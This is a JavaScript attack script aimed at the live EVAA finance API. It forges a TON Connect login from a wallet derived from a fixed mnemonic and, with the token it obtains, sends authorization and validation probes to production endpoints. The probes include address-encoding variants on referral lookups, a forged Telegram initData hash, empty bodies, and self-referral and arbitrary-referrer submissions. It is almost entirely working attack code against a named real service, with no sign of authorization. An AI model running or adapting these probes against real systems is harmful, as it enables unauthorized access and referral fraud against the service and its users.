import { mnemonicToPrivateKey, sign } from '@ton/crypto';
import { WalletContractV4 } from '@ton/ton';
import { beginCell, storeStateInit } from '@ton/core';
import crypto from 'crypto';
const DOMAIN='app.evaa.finance', api='https://api.evaa.space';
async function mkWallet(seed){const kp=await mnemonicToPrivateKey(Array(24).fill(seed));const w=WalletContractV4.create({workchain:0,publicKey:kp.publicKey});return{kp,addr:w.address,si:beginCell().store(storeStateInit(w.init)).endCell()};}
function msg({workchain,hash,domain,timestamp,payload}){const wc=Buffer.alloc(4);wc.writeInt32BE(workchain);const dl=Buffer.alloc(4);dl.writeUInt32LE(Buffer.from(domain).length);const ts=Buffer.alloc(8);ts.writeBigUInt64LE(BigInt(timestamp));const m=Buffer.concat([Buffer.from('ton-proof-item-v2/'),wc,Buffer.from(hash),dl,Buffer.from(domain),ts,Buffer.from(payload)]);return crypto.createHash('sha256').update(Buffer.concat([Buffer.from([0xff,0xff]),Buffer.from('ton-connect'),crypto.createHash('sha256').update(m).digest()])).digest();}
async function login(w){const {payload}=await (await fetch(`${api}/generate-payload`,{method:'POST'})).json();const ts=Math.floor(Date.now()/1000);const sig=sign(msg({workchain:w.addr.workChain,hash:w.addr.hash,domain:DOMAIN,timestamp:ts,payload}),w.kp.secretKey).toString('base64');const r=await fetch(`${api}/check-proof`,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({address:w.addr.toString({bounceable:true}),network:'-239',public_key:Buffer.from(w.kp.publicKey).toString('hex'),proof:{timestamp:ts,domain:{lengthBytes:Buffer.from(DOMAIN).length,value:DOMAIN},signature:sig,payload,state_init:w.si.toBoc().toString('base64')}})});return await r.json();}
const A=await mkWallet('abandon');
const a=A.addr.toString({bounceable:true});
const aUQ=A.addr.toString({bounceable:false});
const aRaw=A.addr.toRawString();
const {token}=await login(A);
const H={'Authorization':'Bearer '+token};
async function req(method,p,body,ct){const r=await fetch(api+p,{method,headers:{...H,...(ct?{'Content-Type':ct}:{})},body});return r.status+' '+(await r.text()).slice(0,200);}
console.log('A bounceable  ', a); console.log('A non-bounce  ', aUQ); console.log('A raw         ', aRaw);
console.log('\n== encoding variants with A token ==');
for(const v of [a,aUQ,aRaw,encodeURIComponent(a)]) console.log(String(v).slice(0,50).padEnd(52), await req('GET',`/query/referral/${v}`));
console.log('\n== telegram initData (forged hash) ==');
const initData = 'user='+encodeURIComponent(JSON.stringify({id:777777,first_name:'t',username:'t'}))+'&auth_date='+Math.floor(Date.now()/1000)+'&hash=deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef';
console.log('forged initData  ', await req('POST',`/query/user/save_init_data/${a}`, initData, 'application/x-www-form-urlencoded'));
console.log('empty body       ', await req('POST',`/query/user/save_init_data/${a}`, '', 'application/x-www-form-urlencoded'));
console.log('\n== referral/save self-referral + arbitrary referrer ==');
console.log('self-ref A<-A    ', await req('POST','/query/referral/save', JSON.stringify({referral_address:a,user_address:a,telegram_id:777777}), 'application/json'));
console.log('referrer=random  ', await req('POST','/query/referral/save', JSON.stringify({referral_address:'EQAiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIiIp3C',user_address:a,telegram_id:777777}), 'application/json'));
